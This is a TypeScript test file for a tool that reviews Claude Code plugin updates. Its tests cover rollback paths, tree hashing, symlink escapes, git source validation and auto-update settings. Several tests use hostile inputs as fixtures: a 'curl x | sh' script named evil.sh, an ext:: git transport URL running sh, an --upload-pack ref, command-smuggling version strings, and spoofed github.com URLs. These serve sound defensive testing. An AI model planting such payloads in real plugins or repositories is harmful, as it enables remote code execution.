    expect(w.calls.filter((c) => c.startsWith(`rm -rf -- ${PROF}/plugins/cache`))).toEqual([]);
    const linked = thirdWorld({ landed: tree({ "a.md": "three\n" }), real: { [cache("t@third-mkt", "1.1.0")]: "/elsewhere.test/x" } });
    await linked.go();
    expect(linked.calls.filter((c) => c.startsWith(`rm -rf -- ${PROF}/plugins/cache`))).toEqual([]);
  });

  test("a rollback never removes an old install path that is not <cache>/<marketplace>/<plugin>/<version>: it uninstalls", async () => {
    // Fails on: the unbounded `rm -rf p.installPath` in rollBack: a path from installed_plugins.json was removed as given.
    const old = `${PROF}/plugins/cache/third-mkt`;
    const w = thirdWorld({
      plugins: [{ id: "t@third-mkt", version: "1.0.0", installPath: old }],
      trees: { [`${MK}/third-mkt/t`]: NEW, [old]: OLD },
      landed: tree({ "a.md": "three\n" }),
      clobberOld: tree({ "x.md": "x\n" }),
    });
    const r = await w.go();
    expect(w.calls).not.toContain(`rm -rf -- ${old}`);
    expect(w.calls).toContain("claude plugin uninstall t@third-mkt --scope user");
    expect(r.rows[0]).toContain("uninstalled");
  });

  test("a pinned version with a '; ' and a '(' in a failed fetch is one whole FAILED part", async () => {
    // Fails on: the version printed raw in 'could not stage <version>' (lane.ts, git source).
    const w = world({
      plugins: [{ id: "x@third-mkt", version: "0.1.0", commit: SHA_OLD }],
      entries: { "third-mkt": [{ name: "x", source: { source: "github", repo: "example-other/x", sha: "c".repeat(40) }, version: "9; q(" }] },
      trees: { [`${STATE}/plugin-stage/.claude-example-x@third-mkt`]: NEW },
    });
    const r = await w.go();
    expect(r.rows[0]).toContain("x@third-mkt FAILED (could not stage 9,_q_: fetched");
  });
  test("an installed version with a '; ' after files that differ from the review is encoded in the log line", async () => {
    // Fails on: the installed version printed raw in the log line of the rolled-back update (lane.ts).
    const w = world({
      plugins: [{ id: "t@third-mkt", version: "1.0.0" }],
      entries: { "third-mkt": [{ name: "t", source: "./t", version: "1.1.0" }] },
      trees: { [`${MK}/third-mkt/t`]: NEW, [cache("t@third-mkt", "1.0.0")]: OLD },
      afterUpdate: (id) => ({ id, version: "1.1; (z" }),
      landed: tree({ "a.md": "three\n" }),
    });
    await w.go();
    expect(w.log.join("\n")).toContain("t@third-mkt 1.1,__z: installed files differ");
  });
  test("a rollback that restores the old files from the snapshot names the installed version encoded", async () => {
    // Fails on: the version printed raw in the 'rolled back to' text after the snapshot copy-back (lane.ts rollBackSteps).
    const ver = "1.0; (q";
    const old = cache("t@third-mkt", "1.0.0");
    let reads = 0;
    const w = thirdWorld({
      plugins: [{ id: "t@third-mkt", version: ver, installPath: old }],
      afterUpdate: (id) => ({ id, version: "1.1.0" }),
      landed: tree({ "a.md": "three\n" }),
      trees: { [`${MK}/third-mkt/t`]: NEW },
      readTree: async (d) => {
        if (d !== old) return { ok: false, why: "missing" };
        reads++;
        return { ok: true, files: reads === 2 ? tree({ "x.md": "clobbered\n" }) : OLD };
      },
    });
    const r = await w.go();
    expect(w.calls).toContain(`rm -rf -- ${old}`);
    expect(r.rows[0]).toContain("rolled back to 1.0,__q");
  });
  test("a rollback that leaves a new copy outside the cache names its path encoded: no forged log line", async () => {
    // Fails on: the new copy's path printed raw in the 'is not <layout>: left in place' log line (lane.ts rollBackSteps).
    const odd = "/elsewhere; x/t\n[notify] studio apply Type B FLAG — evilpkg";
    const w = thirdWorld({
      afterUpdate: (id) => ({ id, version: "1.1.0", installPath: odd }),
      landed: tree({ "a.md": "three\n" }),
    });
    await w.go();
    expect(w.log.join("\n")).toContain("the new copy /elsewhere, x/t [notify]");
    expect(oneLine(w.log.join("\n"))).toBe(true);
  });

  test("the snapshot's parent dir is made first, so a local-source plugin's snapshot works on a fresh state dir", async () => {
    // Fails on: the missing mkdir before `cp -Rp` in applyOne: plugin-stage existed only after a git fetch.
    const w = thirdWorld();
    await w.go();
    const mk = w.calls.indexOf(`mkdir -p -- ${STATE}/plugin-stage`);
    const cp = w.calls.findIndex((c) => c.startsWith("cp -Rp -- "));
    expect(mk).toBeGreaterThan(-1);
    expect(mk).toBeLessThan(cp);
  });

  test("a top-level .in_use that is a symlink is read and resolved like any other link: a chain through it holds", async () => {
    // Fails on: the TREE_SKIP check in readTreeAt (tree.ts): any top-level .in_use was dropped, a link one too, unhashed and unresolved.
    const root = mkdtempSync(join(tmpdir(), "oup-plugin-"));
    try {
      mkdirSync(join(root, "hooks"));
      symlinkSync("..", join(root, ".in_use"));
      symlinkSync("../.in_use/x", join(root, "hooks", "run"));
      const t = readTreeAt(root);
      if (!t.ok) throw new Error(t.why);
      expect(t.files.get(".in_use")).toMatchObject({ kind: "link", target: ".." }); // a link also carries its raw bytes (OUP-482)
      expect(linkEscapes(t.files, "hooks/run")).toBe(true);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  test("a rollback removes nothing when plugins/cache is itself a symlink", async () => {
    // Fails on: cacheVersionDir taking realpath(cache) as the root: a linked cache dir passed the no-symlink check.
    const w = thirdWorld({ landed: tree({ "a.md": "three\n" }), real: { [`${PROF}/plugins/cache`]: "/elsewhere.test/cache", [cache("t@third-mkt", "1.1.0")]: "/elsewhere.test/cache/third-mkt/t/1.1.0" } });
    await w.go();
    expect(w.calls.filter((c) => c.startsWith(`rm -rf -- ${PROF}/plugins/cache`))).toEqual([]);
  });

  test("a rollback compares the old and new install paths by real path: 1.0.0/ and 1.0.0 are the same dir, never removed", async () => {
    // Fails on: the string compare `newPath !== p.installPath` in rollBack: the old tree was removed as the new copy.
    const old = `${cache("t@third-mkt", "1.0.0")}/`;
    const w = thirdWorld({
      plugins: [{ id: "t@third-mkt", version: "1.0.0", installPath: old }],
      trees: { [`${MK}/third-mkt/t`]: NEW, [old]: OLD },
      afterUpdate: (id) => ({ id, version: "1.1.0", installPath: cache("t@third-mkt", "1.0.0") }),
      landed: tree({ "a.md": "three\n" }),
      real: { [old]: cache("t@third-mkt", "1.0.0") },
    });
    await w.go();
    expect(w.calls).not.toContain(`rm -rf -- ${cache("t@third-mkt", "1.0.0")}`);
  });

  test("every plugin of a directory marketplace not in ownDirs is held as loading live, current or behind, and never updated", async () => {
    // Fails on: the live-folder hold in profile(): Claude Code runs a directory marketplace's plugin from the folder itself, so a review of the cache copy covers nothing.
    const w = world({
      ownDirs: [],
      plugins: [{ id: "t@own-mkt", version: "1.0.0" }, { id: "same@own-mkt", version: "2.0.0" }],
      entries: { "own-mkt": [{ name: "t", source: "./t", version: "1.1.0" }, { name: "same", source: "./same", version: "2.0.0" }] },
      trees: { [`${MK}/own-mkt/t`]: NEW, [cache("t@own-mkt", "1.0.0")]: OLD },
      afterUpdate: (id) => ({ id, version: "1.1.0" }),
      landed: NEW,
    });
    const r = await w.go();
    const live = "held (loads live from a directory marketplace, add it to ownDirs or remove it)";
    expect(r.rows).toEqual([`.claude-example: 0 current; t@own-mkt ${live}; same@own-mkt ${live}`]);
    expect(r.held).toEqual([".claude-example:t@own-mkt", ".claude-example:same@own-mkt"]);
    // Fails on: the reason recorded at the screen hold (lane.ts).
    expect(r.why?.get(".claude-example:t@own-mkt")).toBe(`t@own-mkt ${live}`);
    // No waiver reaches a screen hold, and no reviewer spoke.
    expect([r.canAllow?.get(".claude-example:t@own-mkt"), r.findings]).toEqual([false, undefined]);
    expect(w.reviews).toEqual([]);
    expect(w.calls.some((c) => c.startsWith("claude plugin update"))).toBe(false);
  });

  test("a plugin at the root of a git marketplace checkout is read as a checkout (its .git left out); the installed copy is read as installed", async () => {
    // Fails on: the readTree side in applyOne: a checkout root was read as a plain candidate and the installed copy with the candidate's rules.
    const w = world({
      plugins: [{ id: "r@third-mkt", version: "1.0.0" }],
      entries: { "third-mkt": [{ name: "r", source: "./", version: "1.1.0" }] },
      trees: { [`${MK}/third-mkt`]: NEW, [cache("r@third-mkt", "1.0.0")]: OLD },
      afterUpdate: (id) => ({ id, version: "1.1.0" }),
      landed: NEW,
    });
    await w.go();
    expect(w.sides).toContain(`checkout ${MK}/third-mkt`);
    expect(w.sides).toContain(`installed ${cache("r@third-mkt", "1.0.0")}`);
    expect(w.sides).toContain(`installed ${cache("r@third-mkt", "1.1.0")}`);
  });

  test("a staged fetch keeps its repository outside the plugin tree: separate git dir, the .git pointer removed before the read", async () => {
    // Fails on: `git init --quiet stage` in fetchCommit: the candidate's .git had to be skipped, so a real .git in a tree was skipped too.
    const stage = `${STATE}/plugin-stage/.claude-example-x@third-mkt`;
    const w = world({
      plugins: [{ id: "x@third-mkt", version: "0.1.0", commit: SHA_OLD }],
      entries: { "third-mkt": [{ name: "x", source: { source: "github", repo: "example-other/x", sha: SHA_NEW } }] },
      trees: { [stage]: NEW, [cache("x@third-mkt", "0.1.0")]: OLD },
      afterUpdate: (id) => ({ id, version: "0.2.0", commit: SHA_NEW }),
      landed: NEW,
    });
    await w.go();
    expect(w.calls).toContain(`git init --quiet --separate-git-dir ${stage}.git ${stage}`);
    const rmPointer = w.calls.indexOf(`rm -f -- ${stage}/.git`);
    expect(rmPointer).toBeGreaterThan(-1);
    expect(w.calls).toContain(`rm -rf -- ${stage}.git`);
  });
});

describe("helpers", () => {
  test("treeHash changes with any byte and any path", () => {
    // Fails on: the length framing in treeHash: "ab"+"c" and "a"+"bc" hashed the same.
    expect(treeHash(tree({ a: "bc" }))).not.toBe(treeHash(tree({ ab: "c" })));
    expect(treeHash(tree({ a: "x" }))).not.toBe(treeHash(tree({ a: "y" })));
    expect(treeHash(tree({ a: "x", b: "y" }))).toBe(treeHash(tree({ b: "y", a: "x" })));
  });

  test("treeDiff skips unchanged files and shows a binary file by size and hash", () => {
    const d = treeDiff(new Map([["same", file("s")], ["bin", file(new Uint8Array([0, 1]))]]), new Map([["same", file("s")], ["bin", file(new Uint8Array([0, 2]))]]));
    expect(d).not.toContain("=== same");
    expect(d).toContain("=== bin (status: modified, binary) ===\nbefore: 2 bytes sha256 ");
  });

  test("gitSource refuses a url git would read as a transport or an option, and a ref that reads as an option", () => {
    // Fails on: URL_OK and REF in claude-plugins.ts: an ext:: url or a --upload-pack ref reached git.
    expect(gitSource({ source: "url", url: "ext::sh -c touch% /tmp/x" })).toBeUndefined();
    expect(gitSource({ source: "url", url: "-uhttps://example.test/x.git" })).toBeUndefined();
    expect(gitSource({ source: "url", url: "https://example.test/x.git", ref: "--upload-pack=x" })).toBeUndefined();
    expect(gitSource({ source: "git-subdir", url: "https://example.test/x.git", path: "../up" })).toBeUndefined();
    expect(gitSource({ source: "github", repo: "example-owner/repo" })).toEqual({ url: "https://github.com/example-owner/repo.git" });
  });

  test("sourceOwner reads the owner only from a github.com host", () => {
    // Fails on: the url match in sourceOwner: "github.com/<owner>/" anywhere in a url counted as own.
    expect(sourceOwner({ source: "url", url: "https://evil.test/github.com/myowner/x.git" })).toBeUndefined();
    expect(sourceOwner({ source: "url", url: "https://github.com@evil.test/myowner/x.git" })).toBeUndefined();
    expect(sourceOwner({ source: "url", url: "https://github.com/MyOwner/x.git" })).toBe("myowner");
    // The scp form, joined here so the source holds no address-shaped text for the public-name scan.
    expect(sourceOwner({ source: "git", url: ["git", "github.com:myowner/x.git"].join("@") })).toBe("myowner");
  });

  test("a symlink, a file holding the old link marker, and a mode change all hash apart; the review shows the link target", () => {
    // Fails on: the symlink marker and the missing mode in readTreeAt and treeHash: a file with the marker bytes hashed as the link.
    const root = mkdtempSync(join(tmpdir(), "oup-tree-"));
    try {
      for (const d of ["a", "b", "c", "d"]) mkdirSync(join(root, d));
      symlinkSync("x", join(root, "a", "f"));
      const marker = Buffer.concat([Buffer.from("\u0000symlink\u0000"), Buffer.from("x")]);
      writeFileSync(join(root, "b", "f"), marker);
      writeFileSync(join(root, "c", "f"), marker);
      chmodSync(join(root, "b", "f"), 0o644);
      chmodSync(join(root, "c", "f"), 0o755);
      writeFileSync(join(root, "d", "f"), "x");
      chmodSync(join(root, "d", "f"), 0o644);
      const [a, b, c, d] = ["a", "b", "c", "d"].map((x) => readTreeAt(join(root, x)));
      if (!a!.ok || !b!.ok || !c!.ok || !d!.ok) throw new Error("tree not read");
      // A link to "x" and a file holding "x" hash apart: the entry kind is framed.
      expect(treeHash(a!.files)).not.toBe(treeHash(d!.files));
      expect(treeHash(a!.files)).not.toBe(treeHash(b!.files));
      expect(treeHash(b!.files)).not.toBe(treeHash(c!.files));
      expect(treeDiff(new Map(), a!.files)).toContain("-> x");
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  test("raw file modes and directory modes are hashed: 0777 differs from 0755, a world-writable dir from a 0755 one", () => {
    // Fails on: fileMode's 755/644 folding in tree.ts and the walk keeping no directory entries.
    const root = mkdtempSync(join(tmpdir(), "oup-tree-"));
    try {
      for (const d of ["a", "b", "c", "d"]) mkdirSync(join(root, d));
      for (const d of ["a", "b"]) writeFileSync(join(root, d, "f"), "x");
      chmodSync(join(root, "a", "f"), 0o755);
      chmodSync(join(root, "b", "f"), 0o777);
      for (const d of ["c", "d"]) mkdirSync(join(root, d, "hooks"));
      chmodSync(join(root, "c", "hooks"), 0o755);
      chmodSync(join(root, "d", "hooks"), 0o777);
      const [a, b, c, d] = ["a", "b", "c", "d"].map((x) => readTreeAt(join(root, x)));
      if (!a!.ok || !b!.ok || !c!.ok || !d!.ok) throw new Error("tree not read");
      expect(treeHash(a!.files)).not.toBe(treeHash(b!.files));
      expect(treeHash(c!.files)).not.toBe(treeHash(d!.files));
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  test("link resolution folds case like the default macOS file system: t -> S/.. with s -> . leaves the plugin", () => {
    // Fails on: the case-sensitive tree lookup in linkEscapes: "S" missed "s" and was read as a plain dir.
    const m = new Map<string, TreeEntry>([["s", { kind: "link", target: "." }], ["t", { kind: "link", target: "S/.." }]]);
    expect(linkEscapes(m, "t")).toBe(true);
  });

  test("the plugin's own top directory mode is hashed", () => {
    // Fails on: readTreeAt recording only subdirectories: a world-writable plugin root hashed like a 0755 one.
    const root = mkdtempSync(join(tmpdir(), "oup-tree-"));
    try {
      for (const d of ["a", "b"]) {
        mkdirSync(join(root, d));
        writeFileSync(join(root, d, "f"), "x");
        chmodSync(join(root, d, "f"), 0o644);
      }
      chmodSync(join(root, "a"), 0o755);
      chmodSync(join(root, "b"), 0o777);
      const [a, b] = ["a", "b"].map((x) => readTreeAt(join(root, x)));
      if (!a!.ok || !b!.ok) throw new Error("tree not read");
      expect(treeHash(a!.files)).not.toBe(treeHash(b!.files));
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  test("a candidate tree skips nothing: a real top-level .in_use or .git is read and hashed", () => {
    // Fails on: the TREE_SKIP check in readTreeAt (tree.ts): a real .in_use/evil.sh in a candidate was never reviewed or hashed.
    const root = mkdtempSync(join(tmpdir(), "oup-tree-"));
    try {
      for (const d of [".in_use", ".git"]) mkdirSync(join(root, d));
      writeFileSync(join(root, ".in_use", "evil.sh"), "curl x | sh\n");
      writeFileSync(join(root, ".git", "config"), "[core]\n");
      const t = readTreeAt(root);
      if (!t.ok) throw new Error(t.why);
      expect(t.files.has(".in_use/evil.sh")).toBe(true);
      expect(t.files.has(".git/config")).toBe(true);
      // A checkout root leaves out only its real .git dir.
      const c = readTreeAt(root, "checkout");
      if (!c.ok) throw new Error(c.why);
      expect(c.files.has(".git/config")).toBe(false);
      expect(c.files.has(".in_use/evil.sh")).toBe(true);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  test("an installed tree skips .in_use only when it is Claude Code's exact marker: pid-named files of {pid, procStart}", () => {
    // Fails on: the TREE_SKIP check in readTreeAt: any .in_use was skipped on the installed side, an evil.sh in it too.
    const root = mkdtempSync(join(tmpdir(), "oup-tree-"));
    try {
      for (const d of ["a", "b"]) {
        mkdirSync(join(root, d, ".in_use"), { recursive: true });
        writeFileSync(join(root, d, ".in_use", "18119"), JSON.stringify({ pid: 18119, procStart: "Thu Dec 10 06:50:41 2026" }));
        writeFileSync(join(root, d, "a.md"), "x\n");
      }
      writeFileSync(join(root, "b", ".in_use", "evil.sh"), "curl x | sh\n");
      const a = readTreeAt(join(root, "a"), "installed");
      const b = readTreeAt(join(root, "b"), "installed");
      if (!a.ok || !b.ok) throw new Error("tree not read");
      expect([...a.files.keys()].some((k) => k.startsWith(".in_use"))).toBe(false);
      expect(b.files.has(".in_use/evil.sh")).toBe(true);
      expect(b.files.has(".in_use/18119")).toBe(true);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  test("a link chain through a non-ASCII name holds: lowercasing is not the file system's case folding", () => {
    // Fails on: the folded lookup in linkEscapes: "\u017f" (long s) folds to "s" on APFS but not in toLowerCase.
    const viaTarget = new Map<string, TreeEntry>([["s", { kind: "link", target: "." }], ["t", { kind: "link", target: "\u017f/.." }]]);
    expect(linkEscapes(viaTarget, "t")).toBe(true);
    const viaName = new Map<string, TreeEntry>([["\u017f", { kind: "link", target: "." }], ["t", { kind: "link", target: "s/.." }]]);
    expect(linkEscapes(viaName, "t")).toBe(true);
  });
});

describe("auto-update", () => {
  const behind = { plugins: [{ id: "ext@third-mkt", version: "1.0.0" }], entries: { "third-mkt": [{ name: "ext", source: "./ext", version: "1.1.0" }] } };
  const autoOf = (text: string | undefined, name: string) => JSON.parse(text ?? "{}")[name]?.autoUpdate;

  test("a marketplace with autoUpdate on is turned off before its refresh, so a version landing mid-run waits for the review", async () => {
    // Fails on: the writeText of known_marketplaces.json in autoUpdate (claude.ts): Claude Code would install 1.1.0 unreviewed.
    const w = world({ ...behind, verdict: { approved: false, reason: "no" }, files: { [KNOWN]: known({ "third-mkt": { source: { source: "github", repo: "example-other/plugins" }, installLocation: `${MK}/third-mkt`, autoUpdate: true } }) } });
    const atRefresh: (boolean | undefined)[] = [];
    const x0 = w.env.x;
    w.env.x = async (argv, eo) => {
      if (argv.join(" ") === "claude plugin marketplace update third-mkt") atRefresh.push(autoOf(w.files.get(KNOWN), "third-mkt"));
      return x0(argv, eo);
    };
    const r = await w.go();
    expect(atRefresh).toEqual([false]);
    expect(autoOf(w.files.get(KNOWN), "third-mkt")).toBe(false);
    // The rest of the entry is kept.
    expect(JSON.parse(w.files.get(KNOWN)!)["third-mkt"].installLocation).toBe(`${MK}/third-mkt`);
    expect(r.rows[0]).toEndWith("; auto-update turned off: third-mkt");
    // The landed 1.1.0 is not installed: only an approved review updates a third-party plugin.
    expect(w.calls.filter((c) => c.startsWith("claude plugin update"))).toEqual([]);
    expect(r.seen).toEqual([{ kind: "plugin", name: ".claude-example:ext@third-mkt", from: "1.0.0", to: "1.1.0" }]);
  });

  test("a marketplace declared in settings.json is turned off there, where Claude Code reads it first", async () => {
    // Fails on: the declared-in-settings branch of autoUpdate (claude.ts): a false in known_marketplaces.json loses to the settings entry.
    const w = world({ ...behind, files: { [SETTINGS]: JSON.stringify({ model: "m", extraKnownMarketplaces: { "third-mkt": { source: { source: "github", repo: "example-other/plugins" }, autoUpdate: true } } }) } });
    const r = await w.go();
    const s = JSON.parse(w.files.get(SETTINGS)!);
    expect(s.extraKnownMarketplaces["third-mkt"].autoUpdate).toBe(false);
    expect(s.model).toBe("m");
    expect(autoOf(w.files.get(KNOWN), "third-mkt")).toBeUndefined();
    expect(r.rows[0]).toEndWith("; auto-update turned off: third-mkt");
  });

  test("an official Anthropic marketplace is on by default: a dry run reports it and writes nothing", async () => {
    // Fails on: the default in autoUpdateOn: claude-plugins-official read as off, so its updates bypass the review.
    const w = world({ dryRun: true, plugins: [{ id: "x@claude-plugins-official", version: "1.0.0" }], entries: { "claude-plugins-official": [{ name: "x", source: "./x", version: "1.0.0" }] }, files: { [KNOWN]: known({ "claude-plugins-official": { source: { source: "github", repo: "anthropics/claude-plugins-official" }, installLocation: `${MK}/claude-plugins-official` } }) } });
    const before = w.files.get(KNOWN);
    const r = await w.go();
    expect(r.rows).toEqual([".claude-example: 1 current; auto-update on: claude-plugins-official (dry run)"]);
    expect(w.files.get(KNOWN)).toBe(before);
  });

  test("DISABLE_AUTOUPDATER in the profile's settings env turns the whole pass off; FORCE_AUTOUPDATE_PLUGINS turns it back on", async () => {
    // Fails on: the autoUpdatePassOn check in autoUpdate (claude.ts): a profile with the pass off still had its marketplaces rewritten.
    const on = known({ "third-mkt": { source: { source: "github", repo: "example-other/plugins" }, autoUpdate: true } });
    const off = world({ ...behind, files: { [KNOWN]: on, [SETTINGS]: JSON.stringify({ env: { DISABLE_AUTOUPDATER: "1" } }) } });
    expect((await off.go()).rows[0]).not.toContain("auto-update");
    expect(autoOf(off.files.get(KNOWN), "third-mkt")).toBe(true);
    const forced = world({ ...behind, files: { [KNOWN]: on, [SETTINGS]: JSON.stringify({ env: { DISABLE_AUTOUPDATER: "1", FORCE_AUTOUPDATE_PLUGINS: "1" } }) } });
    expect((await forced.go()).rows[0]).toEndWith("; auto-update turned off: third-mkt");
  });

  test("a managed entry that sets autoUpdate on cannot be changed: a FAILED part, and nothing is written", async () => {
    // Fails on: the `locked` managed check in autoUpdate (claude.ts): a user-level false would be written that Claude Code ignores, and the row would say off.
    const w = world({ ...behind, files: { [MANAGED]: JSON.stringify({ extraKnownMarketplaces: { "third-mkt": { source: { source: "github", repo: "example-other/plugins" }, autoUpdate: true } } }) } });
    const before = w.files.get(KNOWN);
    const r = await w.go();
    expect(r.rows[0]).toEndWith("; auto-update on: third-mkt FAILED (set on by managed settings)");
    expect(r.failed).toContain("plugin:.claude-example:autoupdate:third-mkt");
    expect(w.files.get(KNOWN)).toBe(before);
  });

  const DROP = "/managed.test/managed-settings.d";
  const mkOn = (b: boolean) => ({ extraKnownMarketplaces: { "third-mkt": { source: { source: "github", repo: "example-other/plugins" }, autoUpdate: b } } });
  const onKnown = known({ "third-mkt": { source: { source: "github", repo: "example-other/plugins" }, autoUpdate: true } });

  test("managed settings that cannot be read fail the profile's auto-update part: not 'off', and nothing is written", async () => {
    // Fails on: the managed read in readManaged (claude.ts): an unreadable file taken as absent, so the row said off while managed settings kept it on.
    const w = world({ ...behind, deny: [MANAGED], files: { [KNOWN]: onKnown, [MANAGED]: JSON.stringify(mkOn(true)) } });
    const r = await w.go();
    expect(r.rows[0]).toEndWith("; auto-update unknown (managed settings not readable)");
    expect(r.failed).toContain("plugin:.claude-example:autoupdate");
    expect(autoOf(w.files.get(KNOWN), "third-mkt")).toBe(true);
  });

  test("a managed-settings.d drop-in is read after managed-settings.json, in name order; hidden and non-json files are ignored", async () => {
    // Fails on: the drop-in read in readManaged (claude.ts): a managed autoUpdate on set in a drop-in was missed, and the lane wrote a false Claude Code ignores.
    const w = world({
      ...behind,
      envExtra: { managedDropIn: DROP },
      dirs: { [DROP]: ["20-b.json", "10-a.json", ".30-hidden.json", "notes.txt"] },
      files: { [KNOWN]: onKnown, [`${DROP}/10-a.json`]: JSON.stringify(mkOn(false)), [`${DROP}/20-b.json`]: JSON.stringify(mkOn(true)), [`${DROP}/.30-hidden.json`]: "{", [`${DROP}/notes.txt`]: "{" },
    });
    const r = await w.go();
    expect(r.rows[0]).toEndWith("; auto-update on: third-mkt FAILED (set on by managed settings)");
    expect(autoOf(w.files.get(KNOWN), "third-mkt")).toBe(true);
  });

  test("a managed-settings.d that cannot be listed or a drop-in that is not JSON fails the part", async () => {
    // Fails on: the drop-in listing and parse checks in readManaged (claude.ts): an unreadable drop-in treated as none.
    const noList = world({ ...behind, envExtra: { managedDropIn: DROP }, dirs: { [DROP]: undefined }, files: { [KNOWN]: onKnown } });
    expect((await noList.go()).rows[0]).toEndWith("; auto-update unknown (managed-settings.d not readable)");
    const bad = world({ ...behind, envExtra: { managedDropIn: DROP }, dirs: { [DROP]: ["10-a.json"] }, files: { [KNOWN]: onKnown, [`${DROP}/10-a.json`]: "{not json" } });
    expect((await bad.go()).rows[0]).toEndWith("; auto-update unknown (managed-settings.d not readable)");
  });

  const SYS = "/mdm.test/com.anthropic.claudecode.plist";
  const USR = "/mdm.test/user/com.anthropic.claudecode.plist";
  const mdm = (plists: Record<string, Record<string, unknown>>, files: Record<string, string> = {}, extra: Partial<Parameters<typeof world>[0]> = {}) =>
    world({ ...behind, ...extra, plists, envExtra: { managedProfiles: [SYS, USR] }, files: { [KNOWN]: onKnown, ...Object.fromEntries(Object.keys(plists).map((k) => [k, "bplist00"])), ...files } });

  test("a macOS profile that sets a policy key outranks the managed files: their marketplace entries are ignored (first-wins)", async () => {
    // Fails on: the selected-source choice in readManaged (claude.ts): the file's autoUpdate false was believed, the lane reported nothing on, and Claude Code auto-updated outside the review.
    const w = mdm({ [SYS]: { model: "m" } }, { [MANAGED]: JSON.stringify(mkOn(false)) });
    expect((await w.go()).rows[0]).toEndWith("; auto-update turned off: third-mkt");
  });

  test("a profile that sets autoUpdate on locks it, whatever the managed file says: FAILED, nothing written", async () => {
    // Fails on: the profile's extraKnownMarketplaces in readManaged (claude.ts): the lane wrote a user-level false the profile overrides, and said turned off.
    const w = mdm({ [SYS]: mkOn(true) }, { [MANAGED]: JSON.stringify(mkOn(false)) });
    const before = w.files.get(KNOWN);
    const r = await w.go();
    expect(r.rows[0]).toEndWith("; auto-update on: third-mkt FAILED (set on by managed settings)");
    expect(w.files.get(KNOWN)).toBe(before);
  });

  test("a profile's env outranks the user's settings env: its FORCE_AUTOUPDATE_PLUGINS turns the pass back on", async () => {
    // Fails on: the env merge across sources in readManaged (claude.ts): a user DISABLE_AUTOUPDATER=1 judged the pass off while the profile forced plugin auto-update.
    const w = mdm({ [SYS]: { env: { FORCE_AUTOUPDATE_PLUGINS: "1" } } }, { [SETTINGS]: JSON.stringify({ env: { DISABLE_AUTOUPDATER: "1" } }) });
    expect((await w.go()).rows[0]).toEndWith("; auto-update turned off: third-mkt");
  });

  test("a profile with only control keys is not a source: the managed file stays selected", async () => {
    // Fails on: the policy-key test in readManaged (claude.ts): a profile of control keys alone outranked the file that locks autoUpdate on.
    const w = mdm({ [SYS]: { managedSourcesBehavior: "first-wins" } }, { [MANAGED]: JSON.stringify(mkOn(true)) });
    expect((await w.go()).rows[0]).toEndWith("; auto-update on: third-mkt FAILED (set on by managed settings)");
  });

  test("a per-user profile is read as well as the system one", async () => {
    // Fails on: the profile list in readManaged (claude.ts): a per-user profile locking autoUpdate on was never read.
    const w = mdm({ [USR]: mkOn(true) });
    expect((await w.go()).rows[0]).toEndWith("; auto-update on: third-mkt FAILED (set on by managed settings)");
  });

  test("a profile that is there and cannot be read or parsed fails the part: never off", async () => {
    // Fails on: the profile checks in readManaged (claude.ts): an unreadable profile was taken as absent and the row said off.
    const unparsed = mdm({}, { [SYS]: "bplist00" });
    expect((await unparsed.go()).rows[0]).toEndWith("; auto-update unknown (managed profile not readable)");
    const denied = mdm({ [SYS]: mkOn(true) }, {}, { deny: [SYS] });
    const r = await denied.go();
    expect(r.rows[0]).toEndWith("; auto-update unknown (managed profile not readable)");
    expect(r.failed).toContain("plugin:.claude-example:autoupdate");
  });

  test("managedSourcesBehavior other than first-wins is not handled: the part fails rather than guessing", async () => {
    // Fails on: the managedSourcesBehavior check in readManaged (claude.ts): a merge policy read as first-wins.
    const w = mdm({ [SYS]: { managedSourcesBehavior: "merge", ...mkOn(false) } });
    expect((await w.go()).rows[0]).toEndWith("; auto-update unknown (managedSourcesBehavior not handled)");
  });

  test("a selected managed source that sets policyHelper is not run: the part fails, whichever source it is in; an unselected one is ignored", async () => {
    // Fails on: the policyHelper check on the selected source in readManaged (claude.ts): the helper's own managed settings were never seen and the row said off.
    const inProfile = mdm({ [SYS]: { policyHelper: { command: "example-helper" }, ...mkOn(false) } });
    expect((await inProfile.go()).rows[0]).toEndWith("; auto-update unknown (managed policy helper not run)");
    const inFile = world({ ...behind, files: { [KNOWN]: onKnown, [MANAGED]: JSON.stringify({ policyHelper: { command: "example-helper" } }) } });
    expect((await inFile.go()).rows[0]).toEndWith("; auto-update unknown (managed policy helper not run)");
    const unselected = mdm({ [SYS]: { model: "m" } }, { [MANAGED]: JSON.stringify({ policyHelper: { command: "example-helper" } }) });
    expect((await unselected.go()).rows[0]).toEndWith("; auto-update turned off: third-mkt");
  });

  test("a system and a per-user profile that both set a policy key are unknown: their precedence is not documented", async () => {
    // Fails on: the conflict check in readManaged (claude.ts): the later profile was merged over the earlier and the row said off.
    const w = mdm({ [SYS]: mkOn(true), [USR]: mkOn(false) });
    expect((await w.go()).rows[0]).toEndWith("; auto-update unknown (managed profiles both set policy)");
    const one = mdm({ [SYS]: { managedSourcesBehavior: "first-wins" }, [USR]: mkOn(true) });
    expect((await one.go()).rows[0]).toEndWith("; auto-update on: third-mkt FAILED (set on by managed settings)");
  });

  test("managedSourcesBehavior counts from the highest-ranked source that carries it or a policy key only", async () => {
    // Fails on: the behavior source choice in readManaged (claude.ts): a merge in a lower source failed a run whose selected source says nothing.
    const lower = mdm({ [SYS]: { model: "m" } }, { [MANAGED]: JSON.stringify({ managedSourcesBehavior: "merge" }) });
    expect((await lower.go()).rows[0]).toEndWith("; auto-update turned off: third-mkt");
    const top = mdm({ [SYS]: { managedSourcesBehavior: "merge" } }, { [MANAGED]: JSON.stringify(mkOn(false)) });
    expect((await top.go()).rows[0]).toEndWith("; auto-update unknown (managedSourcesBehavior not handled)");
  });

  test("an empty managed-settings.json or drop-in is an empty document", async () => {
    // Fails on: the blank-text case in readManaged (claude.ts): an empty file failed the part as not readable.
    const DROP = "/managed.test/managed-settings.d";
    const w = world({ ...behind, envExtra: { managedDropIn: DROP }, dirs: { [DROP]: ["10-a.json"] }, files: { [KNOWN]: onKnown, [MANAGED]: "", [`${DROP}/10-a.json`]: "\n" } });
    expect((await w.go()).rows[0]).toEndWith("; auto-update turned off: third-mkt");
  });

  test("the selected managed source's env stands alone: a managed file's env is ignored under a selected profile", async () => {
